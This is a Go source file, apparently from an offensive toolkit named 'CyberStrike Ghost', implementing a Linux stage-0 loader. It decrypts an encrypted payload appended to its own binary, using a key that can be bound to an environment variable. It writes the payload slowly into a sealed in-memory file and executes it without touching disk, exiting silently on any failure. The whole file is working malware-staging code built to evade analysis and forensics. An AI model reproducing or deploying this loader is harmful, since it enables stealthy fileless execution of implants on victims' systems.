//go:build linux && amd64

// CyberStrike Ghost Linux in-process ELF loader (Stage-0 equivalent).
//
// The wrapper PE/ELF chain for Windows maps Stage-1 and reflectively loads the
// core PE in-process. On Linux the equivalent no-disk staging decrypts the
// appended sealed Rust core ELF into a sealed memfd and either dlopens the
// shared-object core into this process and calls ghost_entry (same-process ELF
// reflection) or, for legacy ET_EXEC cores, executes it via /proc/self/fd/N.
// No temporary file is ever written to the filesystem.
package main

import (
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"os"
	"strconv"
	"time"

	"golang.org/x/crypto/chacha20poly1305"
	"golang.org/x/sys/unix"
)

const (
	headerSize      = 56
	footerSize      = 32
	pkgMagic        = "CSGHOST1"
	footerMagic     = "CSGHOSTF"
	pkgVersion      = uint32(1)
	aadCore         = "cyberstrike:stage2"
	keyBindingPref  = "cyberstrike-ghost-key-v1|"
	coreKeyLabel    = "cyberstrike/ghost/core/v1"
	dripChunkBytes  = 64 * 1024
	maxCoreBytes    = 192 << 20
	flagLinuxShared = uint32(1)
	configEmbedded  = byte(0)
	configEnvBound  = byte(1)
)

// Populated by internal/ghostbuild via -ldflags -X.
var dripDelayMsText = "0"

func deriveKey(master []byte, label string) []byte {
	h := sha256.New()
	h.Write([]byte(label))
	h.Write([]byte{0})
	h.Write(master)
	return h.Sum(nil)
}

func deriveEnvMaster(name, value string) []byte {
	sum := sha256.Sum256([]byte(keyBindingPref + name + "|" + value))
	return sum[:]
}

func zeroBytes(b []byte) {
	for i := range b {
		b[i] = 0
	}
}

func parseFooter(tail []byte) (uint64, uint64, error) {
	if len(tail) != footerSize || string(tail[0:8]) != footerMagic {
		return 0, 0, errors.New("missing Ghost footer")
	}
	off := binary.LittleEndian.Uint64(tail[8:16])
	size := binary.LittleEndian.Uint64(tail[16:24])
	ver := binary.LittleEndian.Uint32(tail[24:28])
	if ver != pkgVersion || size < headerSize || size > 256<<20 {
		return 0, 0, errors.New("invalid Ghost package footer")
	}
	return off, size, nil
}

func readConfigMaster(cfg []byte) ([]byte, error) {
	if len(cfg) < 1 {
		return nil, errors.New("missing Ghost loader config")
	}
	switch cfg[0] {
	case configEmbedded:
		if len(cfg) != 1+32 {
			return nil, errors.New("invalid embedded master key config")
		}
		master := make([]byte, 32)
		copy(master, cfg[1:])
		return master, nil
	case configEnvBound:
		name := string(cfg[1:])
		if name == "" || len(name) > 255 {
			return nil, errors.New("invalid env binding name")
		}
		value := os.Getenv(name)
		if value == "" {
			return nil, errors.New("environment binding missing")
		}
		return deriveEnvMaster(name, value), nil
	default:
		return nil, errors.New("unknown Ghost loader config mode")
	}
}

func decryptCore(pkg []byte) ([]byte, error) {
	if len(pkg) < headerSize || string(pkg[0:8]) != pkgMagic || binary.LittleEndian.Uint32(pkg[8:12]) != pkgVersion {
		return nil, errors.New("invalid Ghost package header")
	}
	flags := binary.LittleEndian.Uint32(pkg[12:16])
	stage1Off := binary.LittleEndian.Uint64(pkg[16:24])
	stage1Len := binary.LittleEndian.Uint64(pkg[24:32])
	coreOff := binary.LittleEndian.Uint64(pkg[32:40])
	coreLen := binary.LittleEndian.Uint64(pkg[40:48])
	cfgLen := uint64(binary.LittleEndian.Uint32(pkg[48:52]))
	if flags != flagLinuxShared || stage1Off != 0 || stage1Len != 0 ||
		coreLen <= 24+16 || coreLen > maxCoreBytes ||
		coreOff != headerSize+cfgLen || coreOff+cfgLen < coreOff ||
		headerSize+cfgLen > uint64(len(pkg)) ||
		coreOff+coreLen > uint64(len(pkg)) {
		return nil, errors.New("invalid Linux Ghost package layout")
	}
	master, err := readConfigMaster(pkg[headerSize : headerSize+cfgLen])
	if err != nil {
		return nil, err
	}
	defer zeroBytes(master)
	key := deriveKey(master, coreKeyLabel)
	defer zeroBytes(key)
	blob := pkg[coreOff : coreOff+coreLen]
	nonce := blob[:24]
	ct := blob[24:]
	aead, err := chacha20poly1305.NewX(key)
	if err != nil {
		return nil, err
	}
	plain, err := aead.Open(nil, nonce, ct, []byte(aadCore))
	if err != nil {
		return nil, errors.New("core authentication failed")
	}
	if len(plain) < 64 || plain[0] != 0x7f || plain[1] != 'E' || plain[2] != 'L' || plain[3] != 'F' {
		zeroBytes(plain)
		return nil, errors.New("decrypted core is not an ELF image")
	}
	return plain, nil
}

func isSharedELF(core []byte) bool {
	if len(core) < 64 {
		return false
	}
	// ELF e_type at offset 16 (little-endian): ET_DYN = 3.
	return binary.LittleEndian.Uint16(core[16:18]) == 3
}

func writeDrip(fd int, core []byte) error {
	dripMs, _ := strconv.Atoi(dripDelayMsText)
	if dripMs < 0 {
		dripMs = 0
	}
	if dripMs > 1000 {
		dripMs = 1000
	}
	off := 0
	for off < len(core) {
		end := off + dripChunkBytes
		if end > len(core) {
			end = len(core)
		}
		if _, err := unix.Write(fd, core[off:end]); err != nil {
			return err
		}
		off = end
		if off < len(core) && dripMs > 0 {
			time.Sleep(time.Duration(dripMs) * time.Millisecond)
		}
	}
	return nil
}

func runCore(core []byte) error {
	shared := isSharedELF(core)
	fd, err := unix.MemfdCreate("ghost-core", 0)
	if err != nil {
		return err
	}
	if err := writeDrip(fd, core); err != nil {
		zeroBytes(core)
		_ = unix.Close(fd)
		return err
	}
	zeroBytes(core)
	if err := unix.Fchmod(fd, 0o700); err != nil {
		_ = unix.Close(fd)
		return err
	}
	// Prevent modification after write; dlopen/exec only need read/execute.
	seals := unix.F_SEAL_SEAL | unix.F_SEAL_SHRINK | unix.F_SEAL_GROW | unix.F_SEAL_WRITE
	_, _ = unix.FcntlInt(uintptr(fd), unix.F_ADD_SEALS, seals)
	path := "/proc/self/fd/" + strconv.Itoa(fd)
	if shared && sharedLoaderSupported() {
		_, err := callSharedCore(path)
		return err
	}
	return unix.Exec(path, os.Args, os.Environ())
}

func run() error {
	self, err := os.Executable()
	if err != nil {
		return err
	}
	f, err := os.Open(self)
	if err != nil {
		return err
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return err
	}
	size := st.Size()
	if size < int64(headerSize+footerSize) {
		return errors.New("wrapper too small")
	}
	tail := make([]byte, footerSize)
	if _, err := f.ReadAt(tail, size-int64(footerSize)); err != nil {
		return err
	}
	pkgOff, pkgSize, err := parseFooter(tail)
	if err != nil {
		return err
	}
	if pkgOff+pkgSize != uint64(size-footerSize) || pkgOff < 64 || pkgSize > 256<<20 {
		return errors.New("package does not match wrapper size")
	}
	pkg := make([]byte, pkgSize)
	if _, err := f.ReadAt(pkg, int64(pkgOff)); err != nil {
		return err
	}
	core, err := decryptCore(pkg)
	if err != nil {
		return err
	}
	return runCore(core)
}

func main() {
	// Packaged Ghost failures (environment binding mismatch, tampering, bad
	// package) exit silently like the Windows Stage-0/Stage-1 chain.
	_ = run()
	os.Exit(0)
}
